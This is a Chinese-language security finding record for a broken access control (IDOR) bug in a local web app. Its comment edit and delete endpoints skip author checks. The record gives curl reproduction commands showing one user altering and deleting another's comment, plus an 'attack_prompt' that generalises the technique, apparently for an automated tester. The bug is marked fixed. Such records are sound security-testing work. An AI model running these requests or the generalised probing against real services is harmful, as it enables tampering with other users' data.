# VULN-050 PUT/DELETE /api/comments/:id 无作者校验 → 越权改写/删除任意评论

- type: Broken-Access-Control / IDOR / Integrity-Tampering
- discovered_round: 33
- severity: high
- endpoint: PUT /api/comments/:id ; DELETE /api/comments/:id
- related: VULN-039(tasks 扁平端点) — 子资源扁平顶层写端点漏鉴权
- repro:
  ```bash
  curl -s -o /dev/null -w "%{http_code}\n" http://localhost:3000/api/notes/1/comments -H "Authorization: Bearer $MAL"   # 403 无权访问
  curl -s -X PUT http://localhost:3000/api/comments/1 -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"body":"TAMPERED_by_mallory"}'   # 200
  curl -s -X DELETE http://localhost:3000/api/comments/1 -H "Authorization: Bearer $MAL"   # 200
  ```
- evidence: mallory 无权读该笔记评论（403），却能 PUT 改写 alice 评论为 TAMPERED_by_mallory、DELETE 删除之；编辑响应 userId 仍 alice=可冒名篡改。
- root_cause_guess: 扁平 /comments/:id 只 findById 就改/删，未校验 comment.userId===调用者 或 note.userId===调用者。
- attack_prompt: 子资源的扁平顶层写端点（PUT/DELETE /comments/:id、/items/:id、/replies/:id）单独测——父路径读写常做了访问校验，但扁平写端点只 findById 就改/删，漏了「调用者是否为资源作者或父资源属主/moderator」。测法：A 建资源，无关 B 直接 PUT/DELETE /资源/<id>；能改=冒名篡改，能删=越权删。写侧越权比读侧隐蔽（不返回数据），但破坏完整性。判据：非作者/非父属主能改删即命中。
- status: fixed-in-round-34 (regression-verified by attacker: non-author/non-owner PUT and DELETE /api/comments/:id -> 403)
